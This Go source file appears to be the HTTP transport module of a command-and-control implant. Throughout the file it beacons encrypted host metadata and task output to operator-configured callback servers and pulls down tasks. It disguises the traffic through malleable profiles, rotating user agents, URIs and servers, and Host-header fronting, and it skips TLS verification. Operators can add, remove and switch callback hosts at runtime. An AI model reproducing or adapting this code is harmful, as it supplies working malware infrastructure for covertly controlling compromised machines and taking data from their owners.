package main

import (
	"bytes"
	"crypto/tls"
	"encoding/base64"
	"fmt"
	"io"
	"math/rand/v2"
	"net/http"
	"net/url"
	"strings"
)

type httpConnector struct {
	baseConnector
	servers       []string
	ports         []uint16
	useSSL        bool
	hostHeaders   []string
	rotationMode  uint32
	serverIndex   uint32
	hostIndex     uint32
	httpMethod    string
	uris          []string
	uriIndex      uint32
	userAgents    []string
	userAgentIdx  uint32
	legacyHeaders string
	answerPreSize uint32
	answerSize    uint32
	proxyType     uint32
	proxyURL      string
	proxyUser     string
	proxyPass     string
	rsaPublicN    string
	rsaPublicE    string
	beat          []byte
	recv          []byte
	useMalleable  bool
	profile       *malleableProfile
}

const defaultMalleableUserAgent = "Mozilla/5.0"

func newHTTPConnector() *httpConnector {
	return &httpConnector{}
}

func (c *httpConnector) SetProfile(cfg *agentConfig, beat []byte) error {
	c.beat = append([]byte(nil), beat...)
	c.servers = append([]string(nil), cfg.HTTP.Servers...)
	c.ports = append([]uint16(nil), cfg.HTTP.Ports...)
	c.useSSL = cfg.HTTP.UseSSL
	c.hostHeaders = append([]string(nil), cfg.HTTP.HostHeaders...)
	c.rotationMode = cfg.HTTP.RotationMode
	if !validRotationMode(c.rotationMode) {
		c.rotationMode = rotationRoundRobin
	}
	c.proxyType = cfg.HTTP.ProxyType
	c.proxyUser = cfg.HTTP.ProxyUsername
	c.proxyPass = cfg.HTTP.ProxyPassword
	c.rsaPublicN = cfg.HTTP.RSAPublicN
	c.rsaPublicE = cfg.HTTP.RSAPublicE
	c.useMalleable = cfg.HTTP.MalleableText != ""
	if c.useMalleable {
		profile, err := parseMalleableProfile(cfg.HTTP.MalleableText)
		if err != nil {
			return err
		}
		c.profile = profile
	} else {
		c.httpMethod = cfg.HTTP.HTTPMethod
		if c.httpMethod == "" {
			c.httpMethod = http.MethodGet
		}
		c.uris = append([]string(nil), cfg.HTTP.URIs...)
		c.userAgents = append([]string(nil), cfg.HTTP.UserAgents...)
		c.answerPreSize = cfg.HTTP.AnswerPreSize
		c.answerSize = cfg.HTTP.AnswerSize
		c.legacyHeaders = buildLegacyHTTPHeaders(cfg.HTTP.HTTPHeaders, cfg.HTTP.Parameter, beat)
	}
	if c.proxyType != 0 {
		prefix := ""
		if c.proxyType == 2 {
			prefix = "https://"
		}
		c.proxyURL = fmt.Sprintf("%s%s:%d", prefix, cfg.HTTP.ProxyHost, cfg.HTTP.ProxyPort)
	}
	return nil
}

func (c *httpConnector) Exchange(plain []byte, sessionKey []byte) {
	c.recv = nil
	encryptedBeat, err := buildSessionEnvelope(c.beat, sessionKey, c.rsaPublicN, c.rsaPublicE)
	if err != nil {
		return
	}
	var encryptedData []byte
	if len(plain) > 0 {
		inner, err := aesCBCEncrypt(plain, sessionKey)
		if err == nil {
			encryptedData, _ = aesCBCEncrypt(inner, sessionKey)
		}
	}
	var rawResponse []byte
	if c.useMalleable {
		rawResponse = c.sendDataMalleable(encryptedBeat, encryptedData)
	} else {
		rawResponse = c.sendDataLegacy(encryptedData)
	}
	if len(rawResponse) == 0 {
		return
	}
	outer, err := aesCBCDecrypt(rawResponse, sessionKey)
	if err != nil || len(outer) == 0 {
		return
	}
	response, err := aesCBCDecrypt(outer, sessionKey)
	if err != nil {
		return
	}
	c.recv = response
}

func buildLegacyHTTPHeaders(headers string, parameter string, beat []byte) string {
	encodedBeat := base64.StdEncoding.EncodeToString(beat)
	return headers + parameter + ": " + encodedBeat + "\r\n"
}

func (c *httpConnector) sendDataLegacy(encryptedData []byte) []byte {
	if len(c.servers) == 0 || len(c.uris) == 0 || len(c.userAgents) == 0 {
		return nil
	}
	var body []byte
	connected := false
	for attempt := 0; !connected && attempt < len(c.servers); attempt++ {
		respBody, ok := c.doLegacyRequest(encryptedData)
		if ok {
			connected = true
			body = c.legacyResponsePayload(respBody)
		}
		if !connected {
			if c.rotationMode == rotationFallback {
				c.serverIndex = (c.serverIndex + 1) % uint32(len(c.servers))
			} else {
				c.rotateIndices()
			}
		}
		if connected && c.rotationMode != rotationFallback {
			c.rotateIndices()
		}
	}
	return body
}

func (c *httpConnector) doLegacyRequest(encryptedData []byte) ([]byte, bool) {
	requestURL := c.buildURL(c.uris[c.uriIndex])
	httpReq, err := http.NewRequest(c.httpMethod, requestURL, bytes.NewReader(encryptedData))
	if err != nil {
		return nil, false
	}
	httpReq.Header.Set("User-Agent", c.userAgents[c.userAgentIdx])
	for _, header := range splitCRLFHeaders(c.legacyHeaders) {
		name, value, ok := strings.Cut(header, ":")
		if !ok {
			continue
		}
		httpReq.Header.Add(name, strings.TrimLeft(value, " "))
	}
	if len(c.hostHeaders) > 0 {
		httpReq.Host = buildHTTPHostHeader(c.hostHeaders[c.hostIndex], c.useSSL, c.ports[c.serverIndex])
	}
	client := &http.Client{Transport: c.httpTransport()}
	httpResp, err := client.Do(httpReq)
	if err != nil {
		return nil, false
	}
	defer httpResp.Body.Close()
	body, err := io.ReadAll(httpResp.Body)
	if err != nil {
		return nil, false
	}
	return body, httpResp.StatusCode == http.StatusOK
}

func splitCRLFHeaders(headers string) []string {
	fields := strings.FieldsFunc(headers, func(r rune) bool {
		return r == '\r' || r == '\n'
	})
	out := make([]string, 0, len(fields))
	for _, field := range fields {
		if strings.TrimSpace(field) != "" {
			out = append(out, field)
		}
	}
	return out
}

func (c *httpConnector) legacyResponsePayload(body []byte) []byte {
	if len(body) == 0 || uint32(len(body)) < c.answerSize {
		return nil
	}
	dataLen := uint32(len(body)) - c.answerSize
	if c.answerPreSize > uint32(len(body)) || c.answerPreSize+dataLen > uint32(len(body)) {
		return nil
	}
	return append([]byte(nil), body[c.answerPreSize:c.answerPreSize+dataLen]...)
}

func (c *httpConnector) UpdateSessionKey(sessionKey []byte) {
	if len(sessionKey) != 16 || len(c.beat) < 64 {
		return
	}
	copy(c.beat[48:64], sessionKey)
}

func (c *httpConnector) RecvData() []byte { return c.recv }
func (c *httpConnector) RecvClear()       { c.recv = nil }
func (c *httpConnector) Close() error     { c.recv = nil; c.beat = nil; return nil }

func (c *httpConnector) sendDataMalleable(encryptedBeat []byte, encryptedData []byte) []byte {
	if c.profile == nil || len(encryptedBeat) == 0 || len(c.servers) == 0 {
		return nil
	}
	isPost := len(encryptedData) > 0
	var req *malleableHTTPRequest
	var err error
	if isPost {
		req, err = c.profile.buildPostRequest("", encryptedBeat, encryptedData)
	} else {
		req, err = c.profile.buildGetRequest("", encryptedBeat)
	}
	if err != nil {
		return nil
	}
	var tasks []byte
	connected := false
	for attempt := 0; !connected && attempt < len(c.servers); attempt++ {
		resp, ok := c.doMalleableRequest(req)
		if ok {
			connected = true
			if !isPost {
				variant := c.profile.findVariantForURI(c.profile.HTTPGetTransactions, req.URI)
				if parsed, err := c.profile.parseGetResponse(variant, resp); err == nil {
					tasks = parsed
				}
			}
		}
		if !connected {
			if c.rotationMode == rotationFallback {
				c.serverIndex = (c.serverIndex + 1) % uint32(len(c.servers))
			} else {
				c.rotateIndices()
			}
		}
		if connected && c.rotationMode != rotationFallback {
			c.rotateIndices()
		}
	}
	return tasks
}

func (c *httpConnector) doMalleableRequest(req *malleableHTTPRequest) (*malleableHTTPResponse, bool) {
	requestURL := c.buildURL(req.URI)
	httpReq, err := http.NewRequest(req.Method, requestURL, bytes.NewReader(req.Body))
	if err != nil {
		return nil, false
	}
	hasUserAgent := false
	for _, header := range req.Headers {
		name, value, ok := strings.Cut(header, ":")
		if !ok {
			continue
		}
		value = strings.TrimLeft(value, " ")
		if strings.EqualFold(name, "User-Agent") {
			hasUserAgent = true
		}
		if strings.EqualFold(name, "Host") {
			httpReq.Host = value
			continue
		}
		httpReq.Header.Add(name, value)
	}
	if !hasUserAgent {
		userAgent := defaultMalleableUserAgent
		if c.profile != nil && c.profile.UserAgent != "" {
			userAgent = c.profile.UserAgent
		}
		httpReq.Header.Set("User-Agent", userAgent)
	}
	if len(c.hostHeaders) > 0 {
		httpReq.Host = buildHTTPHostHeader(c.hostHeaders[c.hostIndex], c.useSSL, c.ports[c.serverIndex])
	}
	client := &http.Client{Transport: c.httpTransport()}
	httpResp, err := client.Do(httpReq)
	if err != nil {
		return nil, false
	}
	defer httpResp.Body.Close()
	body, err := io.ReadAll(httpResp.Body)
	if err != nil {
		return nil, false
	}
	resp := &malleableHTTPResponse{StatusCode: httpResp.StatusCode, Body: body}
	for name, values := range httpResp.Header {
		for _, value := range values {
			resp.Headers = append(resp.Headers, name+": "+value)
		}
	}
	return resp, httpResp.StatusCode == http.StatusOK
}

func (c *httpConnector) httpTransport() http.RoundTripper {
	tr := &http.Transport{}
	if c.useSSL {
		tr.TLSClientConfig = &tls.Config{InsecureSkipVerify: true}
	}
	if c.proxyType != 0 && c.proxyURL != "" {
		proxyURL := c.proxyURL
		if !strings.Contains(proxyURL, "://") {
			proxyURL = "http://" + proxyURL
		}
		if parsed, err := url.Parse(proxyURL); err == nil {
			if c.proxyUser != "" {
				if c.proxyPass != "" {
					parsed.User = url.UserPassword(c.proxyUser, c.proxyPass)
				} else {
					parsed.User = url.User(c.proxyUser)
				}
			}
			tr.Proxy = http.ProxyURL(parsed)
		}
	}
	return tr
}

func (c *httpConnector) buildURL(uri string) string {
	scheme := "http"
	if c.useSSL {
		scheme = "https"
	}
	return fmt.Sprintf("%s://%s:%d%s", scheme, c.servers[c.serverIndex], c.ports[c.serverIndex], uri)
}

func buildHTTPHostHeader(hostHeader string, useSSL bool, port uint16) string {
	if strings.Contains(hostHeader, ":") {
		return hostHeader
	}
	if (useSSL && port != 443) || (!useSSL && port != 80) {
		return fmt.Sprintf("%s:%d", hostHeader, port)
	}
	return hostHeader
}

func (c *httpConnector) rotateIndices() {
	if len(c.servers) == 0 {
		return
	}
	if c.rotationMode == rotationRandom {
		if !c.useMalleable {
			if len(c.uris) > 0 {
				c.uriIndex = rand.Uint32() % uint32(len(c.uris))
			}
			if len(c.userAgents) > 0 {
				c.userAgentIdx = rand.Uint32() % uint32(len(c.userAgents))
			}
		}
		c.serverIndex = rand.Uint32() % uint32(len(c.servers))
		if len(c.hostHeaders) > 0 {
			c.hostIndex = rand.Uint32() % uint32(len(c.hostHeaders))
		}
		return
	}
	if !c.useMalleable {
		if len(c.uris) > 0 {
			c.uriIndex = (c.uriIndex + 1) % uint32(len(c.uris))
		}
		if len(c.userAgents) > 0 {
			c.userAgentIdx = (c.userAgentIdx + 1) % uint32(len(c.userAgents))
		}
	}
	c.serverIndex = (c.serverIndex + 1) % uint32(len(c.servers))
	if len(c.hostHeaders) > 0 {
		c.hostIndex = (c.hostIndex + 1) % uint32(len(c.hostHeaders))
	}
}

func (c *httpConnector) HostsList(out *wirePacker) bool {
	if len(c.servers) == 0 {
		packHostMessage(out, true, "No callback hosts configured\n")
		return true
	}
	var b strings.Builder
	b.WriteString("Rotation mode: ")
	b.WriteString(rotationModeName(c.rotationMode))
	b.WriteByte('\n')
	for i, host := range c.servers {
		active := ""
		if uint32(i) == c.serverIndex {
			active = " (active)"
		}
		line := fmt.Sprintf("  [%d] %s:%d%s\n", i+1, host, c.ports[i], active)
		if b.Len()+len(line) < 4096 {
			b.WriteString(line)
		}
	}
	packHostMessage(out, true, b.String())
	return true
}

func (c *httpConnector) HostAdd(index uint32, host string, port uint16, out *wirePacker) bool {
	if host == "" {
		packHostMessage(out, false, "Invalid host\n")
		return true
	}
	if index == 0xffffffff {
		index = uint32(len(c.servers))
	}
	if index > uint32(len(c.servers)) {
		packHostMessage(out, false, "Index out of range\n")
		return true
	}
	c.servers = append(c.servers, "")
	copy(c.servers[index+1:], c.servers[index:])
	c.servers[index] = host
	c.ports = append(c.ports, 0)
	copy(c.ports[index+1:], c.ports[index:])
	c.ports[index] = port
	if len(c.servers) > 1 && index <= c.serverIndex {
		c.serverIndex++
	}
	packHostMessage(out, true, fmt.Sprintf("Host added: %s\n", formatHTTPHost(host, port)))
	return true
}

func (c *httpConnector) HostRemove(index uint32, out *wirePacker) bool {
	if index >= uint32(len(c.servers)) {
		packHostMessage(out, false, "Index out of range\n")
		return true
	}
	if len(c.servers) <= 1 {
		packHostMessage(out, false, "Cannot remove the last host\n")
		return true
	}
	removed := formatHTTPHost(c.servers[index], c.ports[index])
	oldIndex := c.serverIndex
	c.servers = append(c.servers[:index], c.servers[index+1:]...)
	c.ports = append(c.ports[:index], c.ports[index+1:]...)
	switch {
	case index < oldIndex:
		c.serverIndex = oldIndex - 1
	case index == oldIndex:
		c.serverIndex = 0
	default:
		c.serverIndex = oldIndex
	}
	if c.serverIndex >= uint32(len(c.servers)) {
		c.serverIndex = 0
	}
	packHostMessage(out, true, fmt.Sprintf("Host removed: %s\n", removed))
	return true
}

func (c *httpConnector) HostSetMode(mode uint32, out *wirePacker) bool {
	if !validRotationMode(mode) {
		packHostMessage(out, false, "Mode must be 1 (round_robin), 2 (fallback) or 3 (random)\n")
		return true
	}
	c.rotationMode = mode
	packHostMessage(out, true, fmt.Sprintf("Host rotation mode set to %s\n", rotationModeName(mode)))
	return true
}

func (c *httpConnector) HostSwitch(index uint32, out *wirePacker) bool {
	if index >= uint32(len(c.servers)) {
		packHostMessage(out, false, "Index out of range\n")
		return true
	}
	c.serverIndex = index
	c.rotationMode = rotationFallback
	packHostMessage(out, true, fmt.Sprintf("Switched to host %d (%s:%d), mode set to fallback\n", index+1, c.servers[index], c.ports[index]))
	return true
}
